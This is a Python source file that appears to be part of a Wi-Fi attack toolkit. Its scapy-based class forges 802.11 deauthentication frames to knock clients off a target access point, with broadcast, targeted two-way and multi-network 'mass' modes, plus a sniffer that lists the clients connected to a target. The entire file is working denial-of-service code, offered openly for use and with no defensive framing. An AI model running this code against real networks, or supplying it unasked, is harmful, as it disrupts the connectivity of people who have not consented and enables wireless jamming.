#!/usr/bin/env python3
"""
Deauthentication Attack Module
Sends deauth packets to disconnect clients from target AP
"""

import time
from scapy.all import *


class DeauthAttacker:
    def __init__(self, interface):
        self.interface = interface
        self.packets_sent = 0
        
    def attack(self, target_bssid, duration=60, packet_count=0):
        """
        Launch deauthentication attack
        :param target_bssid: BSSID of target AP
        :param duration: Attack duration in seconds (0 = continuous)
        :param packet_count: Number of packets per burst
        """
        print(f"[*] Starting deauth attack on {target_bssid}")
        print(f"[*] Duration: {duration} seconds")
        
        # Broadcast address (affects all clients)
        broadcast = "FF:FF:FF:FF:FF:FF"
        
        # Create deauth packet
        # Reason code 7: Class 3 frame received from nonassociated STA
        deauth_packet = RadioTap() / \
                       Dot11(addr1=broadcast, addr2=target_bssid, addr3=target_bssid) / \
                       Dot11Deauth(reason=7)
        
        start_time = time.time()
        
        try:
            while True:
                # Send deauth packets
                sendp(deauth_packet, iface=self.interface, count=10, inter=0.1, verbose=False)
                self.packets_sent += 10
                
                # Print progress
                elapsed = int(time.time() - start_time)
                print(f"\r[*] Packets sent: {self.packets_sent} | Elapsed: {elapsed}s", end='', flush=True)
                
                # Check if duration expired
                if duration > 0 and elapsed >= duration:
                    break
                
                time.sleep(0.5)
                
        except KeyboardInterrupt:
            print(f"\n[*] Attack stopped by user")
        
        print(f"\n[✓] Deauth attack completed")
        print(f"[*] Total packets sent: {self.packets_sent}")
        
    def targeted_attack(self, target_bssid, client_mac, duration=60):
        """
        Launch targeted deauth attack on specific client
        :param target_bssid: BSSID of target AP
        :param client_mac: MAC address of target client
        :param duration: Attack duration in seconds
        """
        print(f"[*] Starting targeted deauth attack")
        print(f"[*] Target AP: {target_bssid}")
        print(f"[*] Target Client: {client_mac}")
        
        # Create deauth packets (bidirectional)
        # From AP to client
        deauth_to_client = RadioTap() / \
                          Dot11(addr1=client_mac, addr2=target_bssid, addr3=target_bssid) / \
                          Dot11Deauth(reason=7)
        
        # From client to AP
        deauth_to_ap = RadioTap() / \
                      Dot11(addr1=target_bssid, addr2=client_mac, addr3=target_bssid) / \
                      Dot11Deauth(reason=7)
        
        start_time = time.time()
        
        try:
            while True:
                # Send both directions
                sendp(deauth_to_client, iface=self.interface, count=5, inter=0.1, verbose=False)
                sendp(deauth_to_ap, iface=self.interface, count=5, inter=0.1, verbose=False)
                self.packets_sent += 10
                
                elapsed = int(time.time() - start_time)
                print(f"\r[*] Packets sent: {self.packets_sent} | Elapsed: {elapsed}s", end='', flush=True)
                
                if duration > 0 and elapsed >= duration:
                    break
                
                time.sleep(0.5)
                
        except KeyboardInterrupt:
            print(f"\n[*] Attack stopped by user")
        
        print(f"\n[✓] Targeted deauth attack completed")
    
    def discover_clients(self, target_bssid, duration=30):
        """
        Discover connected clients to target AP
        :param target_bssid: BSSID of target AP
        :param duration: Scanning duration
        :return: List of client MAC addresses
        """
        print(f"[*] Discovering clients connected to {target_bssid}")
        clients = set()
        
        def packet_handler(packet):
            # Check for data frames
            if packet.haslayer(Dot11):
                # From DS (AP to client)
                if packet.FCfield & 0x2:
                    if packet.addr2 == target_bssid:
                        clients.add(packet.addr1)
                # To DS (client to AP)
                elif packet.FCfield & 0x1:
                    if packet.addr1 == target_bssid:
                        clients.add(packet.addr2)
        
        try:
            print(f"[*] Sniffing for {duration} seconds...")
            sniff(iface=self.interface, prn=packet_handler, timeout=duration, store=False)
        except Exception as e:
            print(f"[!] Error discovering clients: {e}")
        
        clients_list = list(clients)
        print(f"[✓] Found {len(clients_list)} client(s)")
        
        for i, client in enumerate(clients_list, 1):
            print(f"    [{i}] {client}")
        
        return clients_list
    
    def mass_deauth(self, target_bssids, duration=60):
        """
        Launch deauth attack on multiple APs simultaneously
        :param target_bssids: List of target BSSIDs
        :param duration: Attack duration
        """
        print(f"[*] Starting mass deauth attack on {len(target_bssids)} targets")
        
        broadcast = "FF:FF:FF:FF:FF:FF"
        packets = []
        
        # Create deauth packets for all targets
        for bssid in target_bssids:
            packet = RadioTap() / \
                    Dot11(addr1=broadcast, addr2=bssid, addr3=bssid) / \
                    Dot11Deauth(reason=7)
            packets.append(packet)
        
        start_time = time.time()
        
        try:
            while True:
                # Send deauth to all targets
                for packet in packets:
                    sendp(packet, iface=self.interface, count=5, inter=0.05, verbose=False)
                    self.packets_sent += 5
                
                elapsed = int(time.time() - start_time)
                print(f"\r[*] Packets sent: {self.packets_sent} | Elapsed: {elapsed}s", end='', flush=True)
                
                if duration > 0 and elapsed >= duration:
                    break
                
                time.sleep(0.3)
                
        except KeyboardInterrupt:
            print(f"\n[*] Attack stopped by user")
        
        print(f"\n[✓] Mass deauth attack completed")
